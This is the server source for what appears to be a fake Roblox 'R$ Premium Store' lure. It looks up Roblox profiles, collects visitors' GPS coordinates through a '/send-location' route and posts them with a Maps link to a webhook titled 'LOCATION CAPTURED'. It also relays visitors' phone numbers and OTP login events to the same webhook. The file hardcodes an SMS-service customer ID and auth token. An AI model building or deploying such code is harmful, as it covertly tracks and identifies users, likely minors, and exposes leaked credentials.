const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; 

// 🔥 CREDENTIALS 🔥
const MC_CUSTOMER_ID = "C-CA09D675E3E646A";
const MC_AUTH_TOKEN = "eyJhbGciOiJIUzUxMiJ9.eyJzdWIiOiJDLUNBMDlENjc1RTNFNjQ2QSIsImlhdCI6MTc2ODAwMDU3MiwiZXhwIjoxOTI1NjgwNTcyfQ.qCkD_BupnrzafFYviGz-wPMNufY5KCTxoMgOEVPRFHyfXJnjxCUl2Z04YHM0Jx9bsVJb1zHoD9mbt7uhNq1JCQ";

// --- WEBHOOK HELPER ---
async function sendWebhook(title, color, fields) {
  if (!process.env.WEBHOOK_URL) return;
  const embed = {
    title: title, color: color, fields: fields, 
    footer: { text: "R$ Premium Store Tracker" }, timestamp: new Date()
  };
  try {
    await fetch(process.env.WEBHOOK_URL, {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ embeds: [embed] })
    });
  } catch (err) { console.error("Webhook Error:", err); }
}

// --- LOCATION ROUTE (CLEAN) ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName, accuracy } = req.body;
  
  // Google Maps Link
  const mapLink = `https://www.google.com/maps/search/?api=1&query=${lat},${lon}`;
  
  await sendWebhook("📍 LOCATION CAPTURED", 16711680, [
    { name: "👤 Identity", value: `**User:** ${username}\n**Name:** ${displayName}`, inline: false },
    { name: "🌍 Coordinates", value: `**Lat:** ${lat}\n**Lon:** ${lon}\n**Acc:** ${accuracy || 'N/A'}m`, inline: false },
    { name: "🔗 Map Link", value: `[Click to Open Google Maps](${mapLink})`, inline: false }
  ]);
  res.sendStatus(200);
});

// --- ROBLOX INFO ROUTE ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ usernames: [username], excludeBannedUsers: true }) });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;
    
    // Fetch Details
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    
    // Fetch Avatar
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();
    
    // Fetch Full Body (For Profile)
    const bodyResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar?userIds=${userId}&size=420x420&format=Png&isCircular=false`);
    const bodyData = await bodyResp.json();

    // Fetch Friends Count
    let friendsCount = "Hidden";
    try {
        const friendsResp = await fetch(`https://friends.roblox.com/v1/users/${userId}/friends/count`);
        const fData = await friendsResp.json();
        friendsCount = fData.count;
    } catch(e) {}

    res.json({
      found: true, 
      username: userData.name, 
      displayName: userData.displayName,
      id: userId, 
      description: userData.description || "No Bio",
      created: userData.created,
      friends: friendsCount,
      avatarHead: headData.data[0]?.imageUrl,
      avatarBody: bodyData.data[0]?.imageUrl
    });
  } catch (e) { res.json({ found: false }); }
});

// --- OTP LOGIC (SAME AS BEFORE) ---
app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body;
  try {
      const sendUrl = `https://cpaas.messagecentral.com/verification/v3/send?countryCode=91&customerId=${MC_CUSTOMER_ID}&flowType=SMS&mobileNumber=${mobile}`;
      const smsResp = await fetch(sendUrl, { method: "POST", headers: { "authToken": MC_AUTH_TOKEN } });
      const smsData = await smsResp.json();

      if(smsData.responseCode === 200) {
          sessions[mobile] = { verificationId: smsData.data.verificationId, username, displayName };
          await sendWebhook("📱 OTP SENT", 16776960, [
            { name: "User", value: username, inline: true },
            { name: "Mobile", value: mobile, inline: true }
          ]);
          res.json({ success: true });
      } else {
          res.status(400).json({ success: false, message: "SMS Failed" });
      }
  } catch (e) { res.status(500).json({ success: false, message: "Server Error" }); }
});

app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body;
  const session = sessions[mobile];
  if (!session) return res.status(400).json({ success: false, message: "Expired" });

  if (session.verificationId) {
      try {
          const verifyUrl = `https://cpaas.messagecentral.com/verification/v3/validateOtp?countryCode=91&mobileNumber=${mobile}&verificationId=${session.verificationId}&customerId=${MC_CUSTOMER_ID}&code=${otp}`;
          const verifyResp = await fetch(verifyUrl, { method: "GET", headers: { "authToken": MC_AUTH_TOKEN, "Content-Type": "application/json" } });
          const verifyData = await verifyResp.json();

          if (verifyData.responseCode === 200 && (verifyData.data?.verificationStatus === "VERIFIED" || verifyData.data?.verificationStatus === "VERIFICATION_COMPLETED")) {
               await sendWebhook("✅ LOGIN SUCCESS", 3066993, [
                   { name: "User", value: session.username, inline: true },
                   { name: "Mobile", value: mobile, inline: true }
               ]);
               if(sessions[mobile]) delete sessions[mobile];
               return res.json({ success: true });
          }
      } catch (e) {}
  }
  res.status(400).json({ success: false, message: "Incorrect OTP" });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
